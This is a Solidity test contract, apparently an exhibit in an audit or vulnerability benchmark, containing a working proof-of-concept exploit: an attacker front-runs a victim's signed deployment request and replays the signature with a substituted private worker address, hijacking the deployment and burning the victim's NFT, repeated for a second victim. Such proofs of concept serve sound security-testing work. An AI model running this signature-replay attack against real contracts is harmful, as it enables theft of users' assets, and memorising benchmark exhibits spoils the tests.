// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L06_r1 is ExhibitHarness {
    MockERC721 nft;

    function _setup() internal {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
    }

    // one attack round: victim signs, attacker replays with substituted privateWorkerAddress
    function _round(uint256 victimPk, uint256 tokenId, address attackerWorker) internal returns (bytes32 requestID) {
        address victim = vm.addr(victimPk);
        nft.mint(victim, tokenId);
        _victim(victim);

        bytes32 pid = keccak256(abi.encodePacked("proj", tokenId));
        string memory prop = "base64Proposal";
        string memory url = "https://app.crestal.network";

        // victim intends a PUBLIC deployment (no private worker), signs digest
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // attacker front-runs the bundler mempool and submits with substituted privateWorkerAddress
        address attacker = makeAddr("attacker");
        _attacker(attacker);
        vm.startPrank(attacker);
        requestID = blueprint.createAgentWithSigWithNFT(pid, prop, attackerWorker, url, sig, tokenId);
        vm.stopPrank();

        // harmful outcome: attacker's worker hijacked the deployment
        (uint8 st, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(uint256(st), uint256(2), "status not Pickup"); // Status.Pickup
        assertEq(worker, attackerWorker, "attacker worker not assigned");
        // victim's NFT consumed
        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), uint256(2), "NFT not burned");
    }

    function exploit() internal override {
        _setup();
        address attackerWorker = makeAddr("attackerWorker");
        _round(0xA11CE, 1, attackerWorker);
        // repeatable with a second victim
        _round(0xB0B, 2, attackerWorker);
    }
}
